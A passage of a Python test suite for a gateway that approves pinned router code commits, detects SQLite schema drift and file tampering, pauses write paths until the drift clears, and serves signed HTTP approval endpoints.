    for path, name in routercopy.STORES.items():
        data_dir(cfg).mkdir(parents=True, exist_ok=True)
        with closing(sqlite3.connect(data_dir(cfg) / name)) as live, live:
            had = {table for table, in live.execute("SELECT name FROM sqlite_master WHERE type = 'table'")}
            for table, columns in schema[path].items():
                if table not in had:
                    live.execute(f"CREATE TABLE {table} ({', '.join(f'{column} {kind}' for column, kind in columns)})")
                    continue
                has = {column for _, column, *_ in live.execute(f"PRAGMA table_info({table})")}
                for column, kind in columns:
                    if column not in has:
                        live.execute(f"ALTER TABLE {table} ADD COLUMN {column} {kind}")
            if path == "discussion" and "turns" not in had:
                live.execute("INSERT INTO turns (event, discussion, body, state, created, result) VALUES (?,?,?,?,?,?)",
                             (HELD, "9a8b7c6d5e4f3a2b1c0d9e8f", "Rebuild it now.", "held", T0 - 50, "Delivery held: x"))
            if path == "discussion" and ["held_at", "REAL"] in schema[path]["turns"]:
                live.execute("UPDATE turns SET held_at = ? WHERE state IN ('held', 'notice') AND held_at IS NULL",
                             (T0,))


def live_schema(cfg):
    return {path: table_columns(data_dir(cfg) / name) for path, name in routercopy.STORES.items()}


def held_moment(cfg):
    with closing(sqlite3.connect(data_dir(cfg) / routercopy.STORES["discussion"])) as live:
        return live.execute("SELECT held_at FROM turns WHERE event = ?", (HELD,)).fetchone()[0]


def test_the_three_schemas_differ_by_what_each_line_adds_and_by_nothing_else():
    assert (schema_drift(REVIEWED["router"], MAIN["router"]),
            schema_drift(REVIEWED["discussion"], MAIN["discussion"])) == REVIEWED_LACKS
    assert schema_drift(CORRECTED["router"], REVIEWED["router"]) == []
    assert schema_drift(CORRECTED["discussion"], REVIEWED["discussion"]) == [HELD_AT]
    assert CORRECTED["discussion"]["turns"][-5:] == [["wait", "TEXT"], ["wait_at", "REAL"], ["sent_at", "REAL"],
                                                     ["hold", "TEXT"], ["held_at", "REAL"]]


@pytest.mark.parametrize("before,drift,held", [
    # the store as main alone has opened it: both stores lack what the line adds, and both paths are held
    (MAIN, [*REVIEWED_LACKS[0], *REVIEWED_LACKS[1], HELD_AT], ["router", "discussion"]),
    # the store as the reviewed line had opened it: the one column is all that is missing, and one path is held
    (REVIEWED, [HELD_AT], ["discussion"]),
], ids=["a-store-that-main-opened", "a-store-that-the-reviewed-line-opened"])
def test_a_copy_of_the_corrected_line_approved_before_the_directors_reload_is_drift_until_that_reload(
        tmp_path, store, before, drift, held):
    # The landing's order (C8.4). The copy of the corrected line is approved while the live stores are still as the
    # director that runs has made them: the copy expects `turns.held_at`, the store has no such column, and the
    # path is paused, so that every answer through it is refused by C11.1's `router_drift` line. No second approval
    # clears it. It clears by itself at the first check of the stores after the reloaded director has opened them,
    # its connect adding the column and giving each held turn its moment.
    db, cfg, a, b = setup(tmp_path, store)
    opened_by(cfg, before)
    approve(db, cfg, a, "terminal", T0, listed_only=False)
    copy, switches = guard(db, cfg, CORRECTED)
    assert run(copy.check_stores(T0)) == drift and paused(switches) == held
    assert copy.status()["drift"] is True and router_status(db, cfg)["drift"] == {"files": False, "stores": True}
    for path in held:
        with pytest.raises(GatewayError) as refused:
            switches.check_writes(T0, path)
        assert error_body(refused.value, cfg.tz) == (503, {"error": {
            "code": "router_drift", "reason": "This cannot be sent from the inbox: the director's router is not approved on hera. Use the session's terminal.",
            "args": {"path": path}, "retry_after_s": None}})
    assert RECEIPTS[("refused", "router_drift")] == "This cannot be sent from the inbox: the director's router is not approved on hera. Use the session's terminal"
    assert run(copy.check_stores(T0 + 1)) == drift and paused(switches) == held   # and it stays so, check after check
    opened_by(cfg, CORRECTED)                                               # the reload: the line's own connect
    for path in routercopy.STORES:                                          # the stores are now the line's own
        assert schema_drift(CORRECTED[path], live_schema(cfg)[path]) == []
        assert schema_drift(json.loads(json.dumps(live_schema(cfg)[path])), CORRECTED[path]) == []
    assert held_moment(cfg) == T0
    assert run(copy.check_stores(T0 + 5)) == [] and switches.paused() == []
    for path in held:
        switches.check_writes(T0 + 5, path)                                 # refused no more
    assert copy.status()["drift"] is False


@pytest.mark.parametrize("earlier", [REVIEWED, MAIN], ids=["the-reviewed-line", "main"])
def test_a_rollback_to_an_earlier_copy_meets_no_drift_in_a_store_that_the_corrected_line_has_opened(tmp_path, store,
                                                                                                   earlier):
    # The reverse, for the rollback (C8.4; `schema_drift`): the store keeps `turns.held_at`, with the moments in it,
    # and whatever else the corrected line made, and a copy of an earlier commit knows none of it. Tables and
    # columns that only the live store has are no drift, so the earlier copy approved again pauses nothing by its
    # stores, and the earlier director that then opens the store leaves the column and its moments where they are.
    db, cfg, a, b = setup(tmp_path, store)
    opened_by(cfg, CORRECTED)
    assert schema_drift(earlier["discussion"], live_schema(cfg)["discussion"]) == []
    assert schema_drift(earlier["router"], live_schema(cfg)["router"]) == []
    approve(db, cfg, a, "terminal", T0, listed_only=False)
    copy, switches = guard(db, cfg, earlier)
    assert run(copy.check_stores(T0)) == [] and switches.paused() == [] and copy.status()["drift"] is False
    opened_by(cfg, earlier)                                                 # the earlier director's connect
    assert HELD_AT.split(".")[1] in [name for name, _ in live_schema(cfg)["discussion"]["turns"]]
    assert held_moment(cfg) == T0 and run(copy.check_stores(T0 + 1)) == []


def test_guard_reads_no_drift_into_a_store_it_cannot_read(tmp_path, store, monkeypatch):
    db, cfg, a, b = setup(tmp_path, store)
    approve(db, cfg, a, "terminal", T0, listed_only=False)
    schema = copy_schema(tmp_path)
    copy, switches = guard(db, cfg, schema)
    assert run(copy.check_stores(T0)) == [*schema["router"], *schema["discussion"]]  # no store made yet: all drift
    assert paused(switches) == ["router", "discussion"]
    live_stores(cfg, r2=True)
    real = routercopy.table_columns
    def router_store_locked(path):
        if path.name == "discord-qna.sqlite3":
            raise RouterUnavailable("locked")
        return real(path)
    monkeypatch.setattr(routercopy, "table_columns", router_store_locked)
    assert run(copy.check_stores(T0 + 1)) == list(schema["router"])  # the router store's last reading stands
    assert paused(switches) == ["router"]
    monkeypatch.setattr(routercopy, "table_columns", real)
    assert run(copy.check_stores(T0 + 2)) == [] and switches.paused() == []
    monkeypatch.setattr(routercopy, "table_columns", router_store_locked)
    assert run(copy.check_stores(T0 + 3)) == [] and switches.paused() == []  # the clean reading stands

def test_guard_holds_the_store_paths_without_the_copys_schema(tmp_path, store):
    db, cfg, a, b = setup(tmp_path, store)
    approve(db, cfg, a, "terminal", T0, listed_only=False)
    live_stores(cfg, r2=False)
    calls = []
    replies = iter([RunResult(1, None, 0, EMPTY, False), RunResult(None, None, 0, EMPTY, True),
                    RunResult(0, {"router": {}, "discussion": {"turns": [["event"]]}}, 2, EMPTY, False),
                    RunResult(0, copy_schema(tmp_path, r2=True), 2, EMPTY, False)])
    async def launcher(argv, **kw):
        calls.append(argv)
        return next(replies)
    copy = CopyGuard(db, cfg, Switches(db, cfg), run=launcher)
    for at in range(3):  # a failure, a timeout and a reply not of C8.7's shape: no reading, and nothing kept
        assert run(copy.check_stores(T0 + at)) == [] and paused(copy.switches) == ["router", "discussion"]
        assert meta_get(db, "router_copy_stores") is None
    assert run(copy.check_stores(T0 + 3)) == R2_COLUMNS and paused(copy.switches) == ["discussion"]
    assert run(copy.check_stores(T0 + 4)) == R2_COLUMNS and len(calls) == 4

def test_a_schema_that_a_failed_launcher_printed_is_no_reading(tmp_path, store):
    # The runner keeps a failed exit's JSON (the coordinator's ruling on Task 40, in 40d): the schema of a launcher that
    # exited other than 0 is not taken, whatever it printed.
    db, cfg, a, b = setup(tmp_path, store)
    approve(db, cfg, a, "terminal", T0, listed_only=False)
    live_stores(cfg, r2=True)
    async def launcher(argv, **kw):
        return RunResult(1, copy_schema(tmp_path), 2, EMPTY, False)
    copy = CopyGuard(db, cfg, Switches(db, cfg), run=launcher)
    assert run(copy.check_stores(T0)) == [] and paused(copy.switches) == ["router", "discussion"]
    assert meta_get(db, "router_copy_stores") is None

def test_check_stores_never_runs_a_copy_whose_files_differ(tmp_path, store):
    # The launcher's `schema` imports the copy and runs its connect(): never while its files differ from the approved
    # commit's, by an edit or by an entry added beside them (Task 18 review, I-1).
    db, cfg, a, b = setup(tmp_path, store)
    approve(db, cfg, a, "terminal", T0, listed_only=False)
    live_stores(cfg, r2=True)
    calls = []
    copy = CopyGuard(db, cfg, Switches(db, cfg), run=schema_launcher({a: copy_schema(tmp_path)}, calls))
    director = current(db, cfg).dir / "director"
    (director / "discord_qna.py").write_text("tampered")
    assert run(copy.check_stores(T0 + 1)) == [] and calls == [] and paused(copy.switches) == ["router", "discussion"]
    approve(db, cfg, a, "terminal", T0 + 2, listed_only=False)
    (director / "discord_qna").mkdir(); (director / "discord_qna" / "__init__.py").write_text("planted\n")
    assert copy.check_files(T0 + 3) is False
    assert run(copy.check_stores(T0 + 4)) == [] and calls == [] and paused(copy.switches) == ["router", "discussion"]
    approve(db, cfg, a, "terminal", T0 + 5, listed_only=False)  # John's refresh takes the six again
    assert run(copy.check_stores(T0 + 6)) == [] and calls == [a] and copy.switches.paused() == []

def test_a_schema_is_kept_only_from_a_run_the_copy_matched_before_and_after(tmp_path, store):
    # A copy edited while the launcher ran it gave a schema the approved commit may never give: it is no reading, and
    # it is not kept for the commit, so John's refresh of the same commit takes the schema afresh (Task 18 review, I-1).
    db, cfg, a, b = setup(tmp_path, store)
    approve(db, cfg, a, "terminal", T0, listed_only=False)
    live_stores(cfg, r2=True)
    director = current(db, cfg).dir / "director"
    def edit_the_first_run(commit):
        if len(calls) == 1:
            (director / "discord_qna.py").write_text("tampered")
    calls = []
    copy = CopyGuard(db, cfg, Switches(db, cfg),
                     run=schema_launcher({a: copy_schema(tmp_path)}, calls, during=edit_the_first_run))
    assert run(copy.check_stores(T0 + 1)) == [] and paused(copy.switches) == ["router", "discussion"]
    assert meta_get(db, "router_copy_stores") is None
    approve(db, cfg, a, "terminal", T0 + 2, listed_only=False)
    assert run(copy.check_stores(T0 + 3)) == [] and copy.switches.paused() == [] and calls == [a, a]
    assert run(copy.check_stores(T0 + 4)) == [] and calls == [a, a]  # a schema the copy matched throughout is kept

def test_a_reading_holds_only_for_the_copy_it_was_read_against(tmp_path, store):
    # Each store's reading names the commit it was read against; for any other copy it is no reading, and a store path
    # is held from an approval until the new copy's own reading arrives (Task 18 review, I-3).
    db, cfg, a, b = setup(tmp_path, store)
    live_stores(cfg, r2=False)  # the live discussion store has not had R2's migration
    schemas, calls = {a: copy_schema(tmp_path, r2=False)}, []  # b's connect() makes R2's columns, once its schema comes
    copy = CopyGuard(db, cfg, Switches(db, cfg), run=schema_launcher(schemas, calls))
    approve(db, cfg, a, "terminal", T0, listed_only=False)
    assert paused(copy.switches) == ["router", "discussion"]  # held by the approval itself until a's own reading
    assert run(copy.check_stores(T0 + 1)) == [] and copy.switches.paused() == []
    approve(db, cfg, b, "terminal", T0 + 2, listed_only=False)  # at the terminal, which starts no check of its own
    assert paused(copy.switches) == ["router", "discussion"]  # a's clean reading does not govern b
    assert router_status(db, cfg)["drift"] == {"files": False, "stores": False} and copy.status()["drift"] is False
    assert copy.check_files(T0 + 3) is True and paused(copy.switches) == ["router", "discussion"]
    assert run(copy.check_stores(T0 + 4)) == [] and paused(copy.switches) == ["router", "discussion"]  # no schema
    schemas[b] = copy_schema(tmp_path, r2=True)
    assert run(copy.check_stores(T0 + 5)) == R2_COLUMNS and paused(copy.switches) == ["discussion"]
    assert json.loads(meta_get(db, "router_copy_stores")) == {
        "router": {"commit": b, "drift": []}, "discussion": {"commit": b, "drift": R2_COLUMNS}}
    assert router_status(db, cfg)["drift"] == {"files": False, "stores": True} and copy.status()["drift"] is True
    (current(db, cfg).dir / "director" / "discord_qna.py").write_text("tampered")
    assert copy.check_files(T0 + 6) is False and paused(copy.switches) == ["router", "discussion"]
    approve(db, cfg, b, "terminal", T0 + 7, listed_only=False)  # a refresh of b keeps b's own readings
    assert paused(copy.switches) == ["discussion"] and calls == [a, b, b]
    assert drift_records(db) == [
        ("router", "paused"), ("discussion", "paused"), ("router", "resumed"), ("discussion", "resumed"),
        ("router", "paused"), ("discussion", "paused"), ("router", "resumed"), ("router", "paused"),
        ("router", "resumed")]
    assert [body["at"] for body in records(db, "router-drift")][-1] == ts(T0 + 7)  # in the approval's transaction

def test_a_settle_leaves_alone_a_copy_approved_since_its_reads(tmp_path, store, monkeypatch):
    # Task 18 re-review, N1 (the coordinator's ruling): John approves b at the terminal, another process with its own
    # connection to the store, between the gateway's reads of the copy and its settle. The settle reads the copy again
    # in its own transaction and, finding b where its caller read a, changes nothing: b's hold stands.
    db, cfg, a, b = setup(tmp_path, store)
    live_stores(cfg, r2=True)
    with closing(open_store(cfg.store_path)) as terminal:
        approve(terminal, cfg, a, "terminal", T0, listed_only=False)
        copy, switches = guard(db, cfg, copy_schema(tmp_path))
        assert run(copy.check_stores(T0 + 1)) == [] and switches.paused() == []  # a's clean reading
        real_verify = routercopy.verify
        def verify_then_approve_b(info):  # the gateway has read a; John approves b before its settle
            if info.commit == a and current(terminal, cfg).commit == a:
                approve(terminal, cfg, b, "terminal", T0 + 2, listed_only=False)
            return real_verify(info)
        monkeypatch.setattr(routercopy, "verify", verify_then_approve_b)
        assert copy.check_files(T0 + 3) is True and current(db, cfg).commit == b  # a's files, as the gateway read them
    assert paused(switches) == ["router", "discussion"]
    assert drift_records(db) == [("router", "paused"), ("discussion", "paused"),  # a's approval
                                 ("router", "resumed"), ("discussion", "resumed"),  # a's clean reading
                                 ("router", "paused"), ("discussion", "paused")]  # b's approval, and nothing since

def test_an_approval_cannot_come_between_a_settles_snapshot_and_its_changes(tmp_path, store):
    # The reviewer's own interleaving (Task 18 re-review, N1): the terminal's approval of b just after the gateway has
    # taken its snapshot of the pauses under the lock. A settle with a change due takes the snapshot again inside its
    # BEGIN IMMEDIATE, so the approval waits for the settle to commit (here, with no busy timeout, it is refused as
    # locked), and then holds b's paths itself. (The snapshot read with no lock beforehand is another moment, which
    # the next test takes: the coordinator's ruling on Task 20c, the settle's lock.)
    db, cfg, a, b = setup(tmp_path, store)
    live_stores(cfg, r2=True)
    attempts = []
    with closing(open_store(cfg.store_path)) as terminal:
        terminal.execute("PRAGMA busy_timeout=0")  # a write that would wait for the lock fails at once instead
        approve(terminal, cfg, a, "terminal", T0, listed_only=False)
        class Snapshot(Switches):
            def paused(self):
                taken = super().paused()
                if not attempts and db.in_transaction:  # John approves b just after the snapshot under the lock
                    try:
                        approve(terminal, cfg, b, "terminal", T0 + 2, listed_only=False)
                        attempts.append("approved")
                    except sqlite3.OperationalError as error:
                        attempts.append(str(error))
                return taken
        switches = Snapshot(db, cfg)
        copy = CopyGuard(db, cfg, switches, run=fake_runner({"schema": copy_schema(tmp_path)}, []))
        assert run(copy.check_stores(T0 + 1)) == [] and switches.paused() == []  # a's reading, settled whole
        assert attempts == ["database is locked"] and current(db, cfg).commit == a
        approve(terminal, cfg, b, "terminal", T0 + 3, listed_only=False)  # once the settle has committed
    assert paused(switches) == ["router", "discussion"]
    assert drift_records(db)[-2:] == [("router", "paused"), ("discussion", "paused")]

def test_an_approval_between_a_settles_look_and_its_lock_is_found_under_the_lock(tmp_path, store):
    # The coordinator's ruling on Task 20c (the settle's lock): the settle looks with no lock first, and an approval
    # can land between that look and its BEGIN IMMEDIATE. The snapshot taken again under the lock finds b where the
    # caller read a, so the settle changes nothing, and b's own hold stands.
    db, cfg, a, b = setup(tmp_path, store)
    live_stores(cfg, r2=True)
    attempts = []
    with closing(open_store(cfg.store_path)) as terminal:
        approve(terminal, cfg, a, "terminal", T0, listed_only=False)
        class Snapshot(Switches):
            def paused(self):
                taken = super().paused()
                if not attempts and not db.in_transaction:  # John approves b just after the look with no lock
                    approve(terminal, cfg, b, "terminal", T0 + 2, listed_only=False)
                    attempts.append("approved")
                return taken
        switches = Snapshot(db, cfg)
        copy = CopyGuard(db, cfg, switches, run=fake_runner({"schema": copy_schema(tmp_path)}, []))
        assert run(copy.check_stores(T0 + 1)) == [] and attempts == ["approved"]
    assert current(db, cfg).commit == b and paused(switches) == ["router", "discussion"]
    assert drift_records(db) == [("router", "paused"), ("discussion", "paused")]  # a's approval; nothing since

def test_a_settle_with_nothing_to_change_takes_no_write_lock(tmp_path, store):
    # The coordinator's ruling on Task 20c (the settle's lock): check_files runs on the event loop before each write,
    # so a settle that changes nothing reads with no lock and opens no write transaction, and so never waits out the
    # busy timeout behind another process's write.
    db, cfg, a, b = setup(tmp_path, store)
    approve(db, cfg, a, "terminal", T0, listed_only=False)
    live_stores(cfg, r2=True)
    copy, switches = guard(db, cfg, copy_schema(tmp_path))
    assert run(copy.check_stores(T0 + 1)) == [] and switches.paused() == []  # settled: nothing holds a path
    statements = []
    db.set_trace_callback(statements.append)
    try:
        assert copy.check_files(T0 + 2) is True and run(copy.check_stores(T0 + 3)) == []
    finally:
        db.set_trace_callback(None)
    assert statements and not [s for s in statements if s.lstrip().upper().startswith(("BEGIN", "SAVEPOINT"))]
    with closing(open_store(cfg.store_path)) as terminal:
        terminal.execute("BEGIN IMMEDIATE")  # another process holds the write lock
        db.execute("PRAGMA busy_timeout=0")  # a write lock taken now would fail at once
        try:
            assert copy.check_files(T0 + 4) is True and switches.paused() == []
        finally:
            terminal.execute("ROLLBACK")
    assert len(drift_records(db)) == 4  # a's approval held both, a's reading resumed both; nothing since

def test_a_settle_for_no_copy_leaves_alone_a_first_approval_made_since(tmp_path, store, monkeypatch):
    # The other side of the commit comparison (Task 20c's review): the gateway read no copy, and John's first
    # approval, at the terminal, landed before its settle. That approval settled the paths for a in its own
    # transaction; the settle for no copy writes nothing, so it pauses no conductor path.
    db, cfg, a, b = setup(tmp_path, store)
    copy, switches = guard(db, cfg, copy_schema(tmp_path))
    real_current = routercopy.current
    with closing(open_store(cfg.store_path)) as terminal:
        def current_then_approve(connection, config):
            found = real_current(connection, config)
            if connection is db and found is None and current(terminal, cfg) is None:  # John approves a meanwhile
                approve(terminal, cfg, a, "terminal", T0, listed_only=False)
            return found
        monkeypatch.setattr(routercopy, "current", current_then_approve)
        assert copy.check_files(T0 + 1) is False  # as the gateway read it: no copy
    assert real_current(db, cfg).commit == a and paused(switches) == ["router", "discussion"]
    assert drift_records(db) == [("router", "paused"), ("discussion", "paused")]  # a's approval alone

def test_status_counts_what_changed_since_the_copy(tmp_path, store):
    db, cfg, a, b = setup(tmp_path, store)
    copy, switches = guard(db, cfg, copy_schema(tmp_path))
    live_stores(cfg, r2=True)
    approve(db, cfg, a, "terminal", T0, listed_only=False)
    expect = {"commit": a, "approved_at": ts(T0), "commits_since": 0, "files_changed": 0, "drift": False,
              "capabilities": NONE_CAPS}  # the setup's conductor has no venv: no launcher runs, and none are read
    assert copy.status() == expect  # not counted yet
    run(copy.check_stores(T0))
    assert copy.status() == {**expect, "commits_since": 1, "files_changed": 1}
    commit_file(cfg.conductor_dir, "notify_discord.py", "# notify_discord.py at C\n", "C")
    commit_file(cfg.conductor_dir, "direct_threads.py", "# direct_threads.py at D\n", "D")
    (cfg.conductor_dir / "README.md").write_text("not one of the six\n")
    git(cfg.conductor_dir, "add", "README.md"); git(cfg.conductor_dir, "commit", "-q", "-m", "docs")
    run(copy.check_stores(T0 + 1))
    assert copy.status() == {**expect, "commits_since": 3, "files_changed": 2}
    head = git(cfg.conductor_dir, "rev-parse", "HEAD")
    approve(db, cfg, head, "terminal", T0 + 2, listed_only=False)
    assert copy.status() == {"commit": head, "approved_at": ts(T0 + 2), "commits_since": 0, "files_changed": 0,
                             "drift": False, "capabilities": NONE_CAPS}

def test_a_copy_gone_from_the_repository(tmp_path, store, monkeypatch, capsys):
    db, cfg, a, b = setup(tmp_path, store)
    approve(db, cfg, a, "terminal", T0, listed_only=False)
    # as after a rewrite of the conductor's history
    meta_set(db, "router_copy", json.dumps({**current_record(db), "commit": "f" * 40}))
    with pytest.raises(routercopy.GitFailed):
        router_status(db, cfg)
    copy, switches = guard(db, cfg, copy_schema(tmp_path))
    live_stores(cfg, r2=True)
    assert run(copy.check_stores(T0)) == [] and paused(switches) == ["router", "discussion"]  # no files to verify
    assert copy.status()["commits_since"] == 0
    monkeypatch.setattr(builtins, "input", lambda prompt: "y")
    assert main(["--env", "prod", "--state-dir", str(tmp_path), "approve-router"]) == 0
    out = capsys.readouterr()
    assert "cannot list the changes since the approved router copy" in out.err and f"approved {b}" in out.out
    assert current(db, cfg).commit == b and copy.check_files(T0 + 1) is True
    assert paused(switches) == ["router", "discussion"]  # until the stores are read against b
    assert run(copy.check_stores(T0 + 2)) == [] and switches.paused() == []

def test_approve_router_says_when_the_copy_cannot_be_written(tmp_path, store, monkeypatch, capsys):
    # approve-router's dialogue is approve-build's (the Task 37 review): a copy that cannot be written is said on
    # stderr, not raised, and nothing is recorded.
    db, cfg, a, b = setup(tmp_path, store)
    monkeypatch.setattr(builtins, "input", lambda prompt: "y")
    def full(path, data, mode):
        raise OSError(errno.ENOSPC, "No space left on device")
    monkeypatch.setattr(routercopy, "replace_file", full)
    assert main(["--env", "prod", "--state-dir", str(tmp_path), "approve-router", a]) == 1
    assert capsys.readouterr().err == f"cannot approve {a}: No space left on device\n"
    assert current(db, cfg) is None and approvals(db, "router-approve") == []

def stub_conductor(tmp_path):
    """A conductor whose committed connect() functions make the director's two stores as its code does, and whose
    venv's interpreter is the one running the tests, so that the real launcher runs the real copy."""
    repo = tmp_path / "conductor"; (repo / "director").mkdir(parents=True)
    git(repo, "init", "-q"); git(repo, "config", "user.email", "t@example.com"); git(repo, "config", "user.name", "t")
    git(repo, "config", "commit.gpgsign", "false")
    stubs = {name: f"# {name}\n" for name in COPY_FILES} | {
        "monitor_sessions.py": "from pathlib import Path\nCWD = Path(__file__).resolve().parent\n"
                               "STATE = CWD / 'state.json'\nLOG = CWD / 'task-log.md'\n",
        "discord_qna.py": "import sqlite3\nfrom pathlib import Path\n"
                          "DB = Path(__file__).resolve().parent / 'q.sqlite3'\n"
                          f"def connect(path=None):\n    db = sqlite3.connect(path or DB)\n"
                          f"    db.executescript({ROUTER_DDL!r})\n    return db\n",
        "direct_threads.py": "import sqlite3\nfrom pathlib import Path\n"
                             "DB = Path(__file__).resolve().parent / 'd.sqlite3'\n"
                             f"def connect():\n    db = sqlite3.connect(DB)\n"
                             f"    db.executescript({DISCUSSION_DDL!r})\n    return db\n"}
    for name, text in stubs.items():
        (repo / "director" / name).write_text(text)
    git(repo, "add", "."); git(repo, "commit", "-q", "-m", "the stubs")
    (repo / "venv" / "bin").mkdir(parents=True)
    (repo / "venv" / "bin" / "python3").symlink_to(sys.executable)
    return repo

def test_guard_with_the_real_launcher(tmp_path, store):
    repo = stub_conductor(tmp_path)
    (tmp_path / "gateway.toml").write_text(f'lan = "192.168.1.20"\nwg = "10.6.0.1"\nconductor_dir = "{repo}"\n')
    cfg = load_config("prod", state_dir=tmp_path)
    approve(store, cfg, git(repo, "rev-parse", "HEAD"), "terminal", T0, listed_only=False)
    switches = Switches(store, cfg)
    copy = CopyGuard(store, cfg, switches)
    live_stores(cfg, r2=False)
    assert run(copy.check_stores(T0)) == [] and switches.paused() == []
    info = current(store, cfg)
    director = info.dir / "director"
    assert sorted(path.name for path in director.iterdir()) == sorted(COPY_FILES)  # the run cached nothing there
    # The launcher runs under -I -B and imports the copy with sys.dont_write_bytecode set (the coordinator's ruling on
    # Tasks 17 and 18), so its run leaves no bytecode anywhere under director/ and the copy still verifies.
    assert not list(director.rglob("__pycache__")) and verify(info)
    assert copy.check_files(T0) is True
    (data_dir(cfg) / "discord-qna.sqlite3").unlink()  # a live router store from before `presentation`
    with closing(sqlite3.connect(data_dir(cfg) / "discord-qna.sqlite3")) as live, live:
        live.executescript(ROUTER_DDL.replace(
            "CREATE TABLE IF NOT EXISTS presentation (question TEXT PRIMARY KEY, status TEXT);", ""))
    assert run(copy.check_stores(T0 + 1)) == ["presentation"] and paused(switches) == ["router"]
    assert sorted(path.name for path in data_dir(cfg).glob("*.sqlite3")) == ["direct-threads.sqlite3",
                                                                            "discord-qna.sqlite3"]

def app_ctx(tmp_path, store):
    db, cfg, a, b = setup(tmp_path, store)
    switches = Switches(db, cfg)
    live_stores(cfg, r2=True)
    copy = CopyGuard(db, cfg, switches, run=fake_runner({"schema": copy_schema(tmp_path)}, []))
    ctx = Context(cfg=cfg, db=db, clock=FakeClock(float(NOW)), tag_key=bytes(range(32)), pin=PIN,
                  switches=switches, addresses=AddressLimiter(), copy=copy)
    return ctx, a, b

from tests.helpers import enrol  # its first device, the context's iPhone (the whole-branch review's M64)

def test_the_review_and_an_approval_over_http(tmp_path, store):
    ctx, a, b = app_ctx(tmp_path, store)
    d = enrol(ctx)
    async def post(c, body):
        r = await signed(c, "POST", "/v1/router/approve", keyid=d + ".sig", scalar=1, created=NOW,
                         body=json.dumps(body).encode())
        return r.status, await r.json()
    async def go():
        async with client_for(build_app(ctx)) as c:
            r = await signed(c, "GET", "/v1/router", keyid=d + ".sig", scalar=1, created=NOW)
            assert (r.status, await r.json()) == (200, router_status(ctx.db, ctx.cfg))
            status, body = await post(c, {"commit": b})  # the first approval is the terminal's (§16.0)
            assert (status, body["error"]["code"]) == (422, "unknown_commit")
            assert ctx.copy.check_files(NOW) is False and paused(ctx.switches) == ["router", "discussion", "conductor"]
            approve(ctx.db, ctx.cfg, a, "terminal", NOW, listed_only=False)
            assert paused(ctx.switches) == ["router", "discussion"]  # until the stores are read against a
            assert await ctx.copy.check_stores(NOW) == [] and ctx.switches.paused() == []
            r = await signed(c, "GET", "/v1/router", keyid=d + ".sig", scalar=1, created=NOW)
            review = await r.json()
            assert review == router_status(ctx.db, ctx.cfg) and [entry["commit"] for entry in review["commits"]] == [b]
            status, body = await post(c, {"commit": b})
            seq = approvals(ctx.db, "router-approve")[-1]["seq"]
            assert (status, body) == (200, {"commit": b, "approved_at": ts(NOW), "audit_seq": seq})
            assert current(ctx.db, ctx.cfg).commit == b and ctx.switches.paused() == []  # the guard checked at once
            assert {path: reading["commit"] for path, reading in
                    json.loads(meta_get(ctx.db, "router_copy_stores")).items()} == {"router": b, "discussion": b}
            for given, want in (({"commit": b}, (409, "already_approved")), ({"commit": a}, (422, "unknown_commit")),
                                ({"commit": "HEAD"}, (400, "malformed")), ({}, (400, "malformed")),
                                ({"commit": 1}, (400, "malformed"))):
                status, body = await post(c, given)
                assert (status, body["error"]["code"]) == want
            r = await signed(c, "POST", "/v1/router/approve", keyid=d + ".roster", scalar=2, created=NOW,
                             body=json.dumps({"commit": b}).encode())
            assert (r.status, (await r.json())["error"]["code"]) == (403, "sig_required")
    run(go())
    accepted = approvals(ctx.db, "router-approve")
    assert [(body["commit"], body["by"], body.get("keyid")) for body in accepted] == [
        (a, "terminal", None), (b, f"device:{d}", f"{d}.sig")]
    assert {"signature", "signature_input", "content_digest"} <= set(accepted[-1])
    refused = [body for body in records(ctx.db, "router-approve") if body["verdict"] == "refused"]
    assert [(body["code"], body["commit"]) for body in refused] == [
        ("unknown_commit", b), ("already_approved", b), ("unknown_commit", a), ("malformed", None),
        ("malformed", None), ("malformed", None)]
    assert all(body["by"] == f"device:{d}" and body["keyid"] == f"{d}.sig" and "signature" in body for body in refused)

def test_a_phone_approval_holds_the_store_paths_while_its_own_check_runs(tmp_path, store):
    # While the handler awaits the launcher's run for the new copy, other requests run; the earlier copy's clean
    # reading must not let their writes through the new one (Task 18 review, I-3).
    ctx, a, b = app_ctx(tmp_path, store)
    d = enrol(ctx)
    approve(ctx.db, ctx.cfg, a, "terminal", NOW, listed_only=False)
    assert run(ctx.copy.check_stores(NOW)) == [] and ctx.switches.paused() == []  # a's reading: clear
    met = []
    def a_write_meanwhile(commit):
        for path in ("router", "discussion"):
            with pytest.raises(GatewayError) as e:
                ctx.switches.check_writes(NOW, path)
            met.append((commit, path, e.value.code))
    (tmp_path / "b").mkdir()
    calls = []
    ctx.copy = CopyGuard(ctx.db, ctx.cfg, ctx.switches,
                         run=schema_launcher({b: copy_schema(tmp_path / "b")}, calls, during=a_write_meanwhile))
    async def go():
        async with client_for(build_app(ctx)) as c:
            r = await signed(c, "POST", "/v1/router/approve", keyid=d + ".sig", scalar=1, created=NOW,
                             body=json.dumps({"commit": b}).encode())
            return r.status
    assert run(go()) == 200 and calls == [b]
    assert met == [(b, "router", "router_drift"), (b, "discussion", "router_drift")]
    assert ctx.switches.paused() == []  # released by b's own reading, once it came

def test_approve_router_at_the_terminal(tmp_path, store, monkeypatch, capsys):
    db, cfg, a, b = setup(tmp_path, store)
    prompts = []
    def answer(text):
        def ask(prompt):
            prompts.append(prompt)
            if text is None:
                raise EOFError
            return text
        monkeypatch.setattr(builtins, "input", ask)
    def approve_router(*args):
        return main(["--env", "prod", "--state-dir", str(tmp_path), "approve-router", *args])
    answer("y")
    assert approve_router(a[:7]) == 0
    out = capsys.readouterr()
    # amended for F15 of the whole-branch review: the first approval shows the commit it approves, its committer time
    # and its subject, and the six files with their SHA-256 at it, before it asks; and for the residual round's ruling
    # on the re-review of slice D: both questions and the whole output are pinned, the warning of a commit that lacks
    # R1 and R2 (F14) between the files and the approval
    assert prompts == [f"Approve {a}? [y/N] ", f"Approve {a} without R1 and R2? [y/N] "]
    at = ts(float(git(cfg.conductor_dir, "log", "-1", "--format=%ct", a)))
    files = [f"  director/{name} {hashlib.sha256(f'# {name} at A\n'.encode()).hexdigest()}" for name in COPY_FILES]
    assert out.out == "\n".join(["No router copy is approved yet.", f"Commit {a}: {at} A", f"Files at {a[:12]}:",
                                 *files, lacking_warning(a, "R1", "R2"), f"approved {a}"]) + "\n"
    assert out.err == ""
    answer("n")
    assert approve_router() == 1
    out = capsys.readouterr()
    assert prompts[-1] == f"Approve {b}? [y/N] " and out.err == f"not approved: {b}\n"
    approved_at, at = current_record(db)["approved_at"], router_status(db, cfg)["commits"][0]["at"]
